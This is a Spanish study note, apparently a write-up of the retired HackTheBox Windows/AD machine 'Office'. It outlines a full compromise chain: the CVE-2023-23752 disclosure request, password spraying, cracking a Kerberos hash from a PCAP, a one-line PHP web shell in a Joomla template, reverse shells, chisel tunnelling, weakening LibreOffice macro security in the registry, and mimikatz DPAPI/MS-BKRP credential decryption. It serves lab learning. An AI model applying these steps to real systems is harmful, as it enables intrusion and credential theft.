---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Office"
formato: máquina
leido: 
aliases:
  - HTB Office
  - Office
tags:
  - dominio/ad
  - dominio/web
  - plataforma/windows
---

# @htb-office

## De qué va

Máquina **Office** de HackTheBox (Windows, AD, Difícil, retirada). Cadena larga: **Joomla** filtra una pass de BD que reusada da un usuario AD, un **PCAP** entrega un hash Kerberos crackeable, RCE por plantilla, y una escalada en cuatro saltos con **macro de LibreOffice**, abuso de **Registry Editors** y **DPAPI/MS-BKRP**.

## Cadena en una línea

Joomla → **CVE-2023-23752** (info disclosure, pass de BD `H0lOgrams...`) → `kerbrute` enumera users → **password spray** → `dwolfe` → share `SOC Analysis` con un **PCAP** → hash **Kerberos pre-auth** (AS-REQ etype 18, `hashcat -m 19900`) → `tstark:playboy69` → **RCE** por plantilla Joomla → `web_account` → `RunasCs` a `tstark` → **chisel** al portal interno 8083 → **macro ODT** que abre `PPotts` (habilitada bajando `MacroSecurityLevel` por estar en **Registry Editors**) → `PPotts` → **DPAPI + MS-BKRP** (`mimikatz dpapi::masterkey /rpc`) descifra las creds de `hhogan` → DA.

## Foothold — Joomla, spray y crack de PCAP

> **Técnica:** [[MOC - AD enumeración]] · [[Autenticación - password spraying]] · [[Reutilización de contraseñas]] · [[Kerberoasting - matriz de referencia]] (AS-REQ pre-auth, etype 18)
>
> 1. **CVE-2023-23752:** `GET /api/index.php/v1/config/application?public=true` filtra la config → pass de BD `H0lOgrams4reTakIng0Ver754!`. No entra a Joomla (es de MySQL).
> 2. `kerbrute userenum` saca users válidos; **spray** con esa pass → `dwolfe`. `smbclient` → share `SOC Analysis` con `Latest-System-Dump.pcap`.
> 3. En Wireshark filtro Kerberos: un **AS-REQ** de `tstark` con timestamp cifrado (pre-auth, etype 18). Lo formateo `$krb5pa$18$...` y `hashcat -m 19900` con rockyou → `playboy69`.
> 4. **Confirma:** `tstark` entra al admin de Joomla (`/administrator`).

^foothold

## RCE y lateral — plantilla, RunasCs, chisel, macro

> **Técnica:** [[MOC - Shells]] · [[RunasCs - ejecución como otro usuario]] · [[chisel - túnel reverso]] · [[LibreOffice macro - ejecución de código]]
>
> 1. Edito `Cassiopeia/index.php` con `<?php system($_GET['cmd']); ?>` → RCE como `web_account`; descargo `nc64.exe` → reverse shell.
> 2. Con `playboy69`, `RunasCs.exe tstark playboy69 "nc64 ..."` → shell `tstark`. `netstat` revela el portal interno **8083**; lo expongo con `chisel R:8083:127.0.0.1:8083`.
> 3. El portal acepta `.odt`; la carpeta `applications` es escribible por `web_account` y `PPotts` la abre con **LibreOffice**. Genero un ODT malicioso (`openoffice_document_macro`).
> 4. La macro no corre: `MacroSecurityLevel=0x3`. Pero `tstark` está en **Registry Editors** → `reg add HKLM\...\MacroSecurityLevel /d 0`. Resubo el ODT → shell `PPotts`.

^lateral

## Root — DPAPI + MS-BKRP

> **Técnica:** [[MOC - AD volcado de credenciales]] · [[DPAPI - descifrado de credenciales]] · [[AD volcado de credenciales - matriz de referencia]]
>
> 1. Como `PPotts`, `cmdkey /list` muestra creds guardadas de `office\hhogan` (blob DPAPI). No tengo su pass, pero soy el dueño de la master key.
> 2. **MS-BKRP:** `mimikatz dpapi::masterkey /in:...\protect\[SID]\<guid> /rpc` pide al DC que descifre mi propia master key. Con ella descifro el blob de credenciales de `hhogan`.
> 3. **Confirma:** creds de `hhogan` (grupo privilegiado) → camino al DA.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Autenticación - password spraying]] · [[Reutilización de contraseñas]] · [[DPAPI - descifrado de credenciales]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-office`)
- [ ] Candidato a zettel: **hash Kerberos pre-auth desde un PCAP** (AS-REQ etype 18 → hashcat 19900); vector de credenciales poco usado.
- [ ] Candidato a zettel: **DPAPI master key vía MS-BKRP** (`dpapi::masterkey /rpc` fuerza al DC a descifrar). Enlace naranja arriba.
- [ ] Candidato a zettel: **abuso de Registry Editors** para bajar políticas en HKLM (acá, macro security de LibreOffice).

## Notas

La más larga del lote: siete identidades. El patrón vertebral es **reúso y credenciales filtradas** (Joomla → spray → PCAP → DPAPI), con dos escalones de config: la macro necesita que *otra* identidad (`tstark`, en Registry Editors) debilite la política. El root de MS-BKRP es la joya transferible: con la membresía correcta, el DC descifra tu propia DPAPI sin conocer la pass.
